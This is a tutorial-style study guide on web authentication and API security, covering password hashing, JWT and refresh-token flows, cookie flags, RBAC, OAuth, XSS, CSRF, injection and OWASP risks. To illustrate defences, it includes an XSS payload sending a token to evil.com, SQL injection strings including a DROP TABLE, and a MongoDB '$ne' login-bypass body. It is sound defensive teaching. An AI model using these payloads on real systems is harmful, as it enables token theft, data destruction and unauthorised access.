# Authentication & Security

> **In one line:** **authentication** proves *who* you are, **authorisation** decides *what* you can do, and security means **never trusting input** and **keeping secrets secret**.

---

## 1. Authentication vs authorisation 🪪

| | Authentication (AuthN) | Authorisation (AuthZ) |
|---|---|---|
| Question | **Who are you?** | **What are you allowed to do?** |
| Example | login with email + password, OTP, Google | only admins can delete users |
| Fails with | **401** Unauthorized | **403** Forbidden |
| Happens | first | after authentication |

---

## 2. Passwords: hashing & salting 🧂

| Term | Meaning |
|---|---|
| **Encryption** | two-way (can decrypt with a key). ❌ Not for passwords |
| **Hashing** | one-way. ✅ Store only the hash |
| **Salt** | random value added to each password before hashing → same password, different hashes; defeats **rainbow tables** |
| **Slow hash** | bcrypt / argon2 / scrypt are deliberately slow (cost factor) → brute force is expensive |

```js
const hash = await bcrypt.hash('myPassword', 12);  // 12 = cost (2^12 rounds); salt generated & stored inside the hash
// $2b$12$<22-char salt><31-char hash>
const ok = await bcrypt.compare('myPassword', hash);
```

> ❌ Never use MD5 / SHA-256 alone for passwords: they're **fast**, so attackers can try billions per second.
>
> ⚠️ bcrypt is CPU-heavy. It's async in Node (runs in the thread pool), but a very high cost still slows logins.

---

## 3. JWT architecture 🎫

```
header.payload.signature
eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiI0MiIsInJvbGUiOiJhZG1pbiIsImV4cCI6MTcwMDAwMDAwMH0.abc123...
```

| Part | Contains |
|---|---|
| Header | algorithm (`HS256`, `RS256`), type |
| Payload (claims) | `sub` (user id), `role`, `iat` (issued at), `exp` (expires) |
| Signature | `HMAC(header + payload, secret)` → proves nobody changed it |

> ⚠️ The payload is **base64url-encoded, NOT encrypted.** Anyone can read it. Never put passwords or sensitive data in it.

### The flow

```
1. POST /login {email, password}
2. Server checks password → signs JWT → sends it
3. Client sends it on each request:  Authorization: Bearer <token>  (or a cookie)
4. Server verifies the signature + exp → trusts the claims → no DB lookup needed (stateless)
```

| HS256 | RS256 |
|---|---|
| one **shared secret** signs and verifies | **private key** signs, **public key** verifies |
| simple, single service | many services can verify without being able to sign (microservices, SSO) |

---

## 4. Access token vs refresh token 🔄

| | Access token | Refresh token |
|---|---|---|
| Purpose | call APIs | get a **new access token** |
| Lifetime | **short** (5–15 min) | **long** (7–30 days) |
| Sent | on every API request | only to `/auth/refresh` |
| Stored | memory (or HttpOnly cookie) | **HttpOnly, Secure, SameSite cookie** |
| If stolen | damage limited to minutes | dangerous → rotation + revocation |
| Stored on server? | no (stateless) | **yes** (hashed in DB/Redis) so it can be revoked |

### Refresh flow with rotation

```
Client ──API call with access token──▶ 401 (expired)
Client ──POST /auth/refresh (cookie)──▶ Server:
                                         1. verify refresh token + find it in DB
                                         2. delete old refresh token (ROTATION)
                                         3. issue new access + new refresh token
Client ◀── new tokens ── retries the original call
```

**Reuse detection:** if an **already-used** refresh token comes back, someone stole it → revoke **all** of that user's sessions.

```js
router.post('/refresh', async (req, res) => {
  const token = req.cookies.refreshToken;
  if (!token) return res.sendStatus(401);
  const payload = jwt.verify(token, process.env.REFRESH_SECRET);
  const stored = await RefreshToken.findOneAndDelete({ tokenHash: sha256(token) });
  if (!stored) {                                    // reuse → possible theft
    await RefreshToken.deleteMany({ userId: payload.sub });
    return res.sendStatus(403);
  }
  const { accessToken, refreshToken } = await issueTokens(payload.sub);
  res.cookie('refreshToken', refreshToken, { httpOnly: true, secure: true, sameSite: 'strict', path: '/api/auth' });
  res.json({ accessToken });
});
```

**Logout:** delete the refresh token from the DB + clear the cookie. The access token dies on its own in minutes (or add it to a Redis **denylist** until `exp` for instant logout).

---

## 5. Cookies: HttpOnly, Secure, SameSite 🍪

```js
res.cookie('refreshToken', token, {
  httpOnly: true,      // JS can't read it → XSS can't steal it
  secure: true,        // only sent over HTTPS
  sameSite: 'strict',  // not sent on cross-site requests → blocks CSRF
  maxAge: 7 * 24 * 60 * 60 * 1000,
  path: '/api/auth',   // only sent to these routes
});
```

| SameSite | Sent on cross-site requests? | Use |
|---|---|---|
| `Strict` | never | most secure; user arriving from a link isn't logged in at first |
| `Lax` (browser default) | only top-level GET navigations | good default |
| `None` | always (**requires `Secure`**) | frontend and API on different sites |

### Cookie auth vs bearer tokens

| | Cookie (HttpOnly) | `Authorization: Bearer` header |
|---|---|---|
| Sent | automatically by the browser | your code adds it |
| XSS can steal it? | ❌ no | ✅ yes, if stored in localStorage |
| CSRF risk? | ✅ yes → SameSite / CSRF token | ❌ no |
| Mobile apps / other services | awkward | ✅ natural |

---

## 6. RBAC: role-based access control 👮

```js
const PERMISSIONS = {
  admin:   ['user:read', 'user:write', 'user:delete', 'course:write'],
  teacher: ['course:write', 'user:read'],
  student: ['course:read'],
};

const can = perm => (req, res, next) =>
  PERMISSIONS[req.user.role]?.includes(perm) ? next() : res.status(403).json({ message: 'Forbidden' });

router.delete('/users/:id', auth, can('user:delete'), deleteUser);
```

Also check **ownership**: a student can edit **their own** profile, not someone else's:

```js
if (req.user.role !== 'admin' && order.userId.toString() !== req.user.id) throw new AppError('Forbidden', 403);
```

> ⚠️ Missing ownership checks = **IDOR / Broken Access Control**, #1 in OWASP Top 10. Changing `/orders/101` to `/orders/102` must not show someone else's order.

---

## 7. OAuth 2.0 & SSO 🔑

### OAuth 2.0: "Login with Google"

OAuth is **delegated authorisation**: your app gets limited access **without seeing the user's password**. **OpenID Connect (OIDC)** adds an **ID token** on top for **authentication** (who the user is).

**Authorization Code flow (+ PKCE):**

```
1. User clicks "Login with Google" → redirected to Google with client_id, redirect_uri, scope, state
2. User logs in at Google and consents
3. Google redirects back:  /callback?code=XYZ&state=...
4. YOUR SERVER exchanges code + client_secret for tokens (back channel, secure)
5. Server reads the ID token (email, name) → finds/creates the user → creates its own session/JWT
```

| Term | Meaning |
|---|---|
| Resource owner | the user |
| Client | your app |
| Authorization server | Google / Auth0 / Cognito / Keycloak |
| Scope | what you're allowed (`email profile`) |
| `state` | random value to prevent CSRF on the callback |
| **PKCE** | protects the code exchange for SPAs/mobile apps that can't keep a secret |

### SSO: Single Sign-On

Log in **once** → access many apps (Gmail, YouTube, Drive). A central **identity provider** (Okta, Azure AD, Keycloak) issues tokens trusted by all apps. Protocols: **SAML** (enterprise, XML), **OIDC** (modern, JSON/JWT).

---

## 8. XSS: Cross-Site Scripting 💉

An attacker gets **their JavaScript** to run on **your page** → steals tokens, acts as the user.

```html
<!-- user's "comment" saved and shown to everyone -->
<img src=x onerror="fetch('https://evil.com?c=' + localStorage.token)">
```

| Type | How |
|---|---|
| Stored | saved in the DB, shown to others |
| Reflected | in the URL, echoed back |
| DOM-based | frontend code puts URL data into `innerHTML` |

| Defence |
|---|
| **Escape output**: React escapes `{text}` automatically ✅ |
| Avoid `dangerouslySetInnerHTML` / `innerHTML`; if needed, sanitise with **DOMPurify** |
| **Content-Security-Policy** header (blocks inline/unknown scripts) |
| Tokens in **HttpOnly** cookies (JS can't read them) |
| Validate URLs (`javascript:` links) |

---

## 9. CSRF: Cross-Site Request Forgery 🎭

The user is logged in to `bank.com`. They visit `evil.com`, which secretly submits a form to `bank.com/transfer`. The browser **attaches the bank cookie automatically**.

| Defence |
|---|
| `SameSite=Strict/Lax` cookies ⭐ |
| **CSRF token**: random token in a form/header that the attacker's site can't read |
| Check the `Origin` / `Referer` header |
| Don't change data with GET |
| Bearer tokens in headers aren't auto-sent → not vulnerable |

> 🧠 **XSS** = attacker runs code **on your site**. **CSRF** = attacker makes the user's browser send a request **from another site**.

---

## 10. SQL injection & NoSQL injection 💉

### SQL injection

```js
// ❌ string concatenation
db.query(`SELECT * FROM users WHERE email = '${email}'`);
// email = "' OR '1'='1"  → returns every user
// email = "'; DROP TABLE users; --"

// ✅ parameterised query: data is never treated as SQL
db.query('SELECT * FROM users WHERE email = @email', { email });   // mssql
db.query('SELECT * FROM users WHERE email = ?', [email]);          // mysql
```

### NoSQL injection (MongoDB)

```js
// Body: { "email": "admin@x.com", "password": { "$ne": null } }
User.findOne({ email: req.body.email, password: req.body.password }); // ❌ matches any password!
```

| Defence |
|---|
| **Validate types**: password must be a string (zod/joi) |
| Cast: `String(req.body.email)` |
| `express-mongo-sanitize` (strips keys starting with `$` or containing `.`) |
| Mongoose `strictQuery`, schemas |
| Never pass `req.body` / `req.query` straight into a query |

---

## 11. Helmet, CORS & input sanitisation 🪖

```js
app.use(helmet());   // sets secure headers in one line
```

| Header (set by helmet) | Protects against |
|---|---|
| `Content-Security-Policy` | XSS, data injection |
| `Strict-Transport-Security` (HSTS) | forces HTTPS |
| `X-Frame-Options` / `frame-ancestors` | **clickjacking** (your site in an iframe) |
| `X-Content-Type-Options: nosniff` | MIME sniffing |
| removes `X-Powered-By` | hides that you use Express |

**CORS security:**
- ❌ `origin: '*'` with credentials (browsers block it anyway).
- ❌ reflecting any `Origin` header back.
- ✅ explicit **whitelist** of origins.
- Remember: CORS protects **browsers**. It does **not** stop curl/Postman → still need auth.

**Sanitisation vs validation:** validation **rejects** bad input (wrong type, too long); sanitisation **cleans** it (trim, escape HTML, strip `$`). Do both.

---

## 12. Secrets & environment variables 🤫

| ✅ Do | ❌ Don't |
|---|---|
| `.env` locally, in `.gitignore` | commit secrets to Git |
| Secret managers in production: **AWS Secrets Manager / SSM Parameter Store**, Vault | hard-code keys in code |
| Different secrets per environment | reuse prod secrets in dev |
| **Rotate** keys regularly; least-privilege IAM roles | log tokens or passwords |
| Validate env at startup (zod) → fail fast | send secrets to the frontend (`VITE_`/`REACT_APP_` vars are **public**) |

> 💡 If a secret is ever committed, **rotate it**. Deleting the commit isn't enough; it's in the history and maybe already copied.

---

## 13. HTTPS & TLS 🔒

**HTTPS = HTTP over TLS.** TLS gives **encryption** (no eavesdropping), **integrity** (no tampering) and **authentication** (certificate proves the server is really `myapp.com`).

**TLS handshake (simplified):**

```
1. Client hello: supported versions + ciphers
2. Server hello + CERTIFICATE (signed by a trusted CA)
3. Client verifies the certificate chain
4. Key exchange (ECDHE) → both sides derive the same SESSION KEY
5. Everything after is encrypted with fast SYMMETRIC encryption (AES)
```

> Asymmetric crypto is used only to **agree on a key**; data uses **symmetric** encryption because it's much faster.

In practice: TLS terminates at **Nginx / AWS ALB / CloudFront**; certificates from **Let's Encrypt** or **AWS ACM**; add **HSTS**.

---

## 14. OWASP Top 10 (2021) 🔟

| # | Risk | Example / fix |
|---|---|---|
| A01 | **Broken Access Control** | IDOR → check ownership/roles on every request |
| A02 | Cryptographic Failures | plain-text passwords, no HTTPS → bcrypt, TLS |
| A03 | **Injection** (SQL, NoSQL, XSS, command) | parameterised queries, validation, escaping |
| A04 | Insecure Design | no rate limit on OTP → threat modelling |
| A05 | Security Misconfiguration | default passwords, stack traces in prod, open S3 bucket |
| A06 | Vulnerable Components | old packages → `npm audit`, Dependabot |
| A07 | Identification & Authentication Failures | weak passwords, no lockout, no MFA |
| A08 | Software & Data Integrity Failures | unverified updates/CI pipelines, unsigned webhooks |
| A09 | Logging & Monitoring Failures | attacks go unnoticed → audit logs, alerts |
| A10 | SSRF | server fetches a user-supplied URL → allow-list hosts |

---

## 15. Securing a REST API: the full answer 🛡️

> 🗣️ "I secure an API in layers:
> 1. **Transport:** HTTPS everywhere, HSTS.
> 2. **Authentication:** short-lived JWT access tokens + rotating refresh tokens in HttpOnly, Secure, SameSite cookies; bcrypt for passwords; MFA for sensitive accounts.
> 3. **Authorisation:** role and ownership checks on every endpoint, on the server.
> 4. **Input:** validate with zod/joi, parameterised queries, sanitise against NoSQL injection, limit body size.
> 5. **Abuse:** rate limiting (stricter on login/OTP), account lockout, CAPTCHA.
> 6. **Headers & CORS:** helmet, a strict CORS whitelist.
> 7. **Secrets:** environment variables / secret manager, rotation, least-privilege IAM.
> 8. **Dependencies:** npm audit, Dependabot.
> 9. **Monitoring:** structured logs, audit trails, alerts, no stack traces in production responses."

---

## ✅ Key takeaways

- 401 = not authenticated; 403 = not authorised.
- Hash passwords with bcrypt/argon2 (salted, slow). Never encrypt or plain-hash them.
- JWT payload is readable; the signature only proves integrity.
- Short access token + rotating, revocable refresh token in an HttpOnly cookie.
- XSS → escape + CSP + HttpOnly. CSRF → SameSite + CSRF tokens.
- Injection → parameterise and validate types. Access control → check ownership every time.
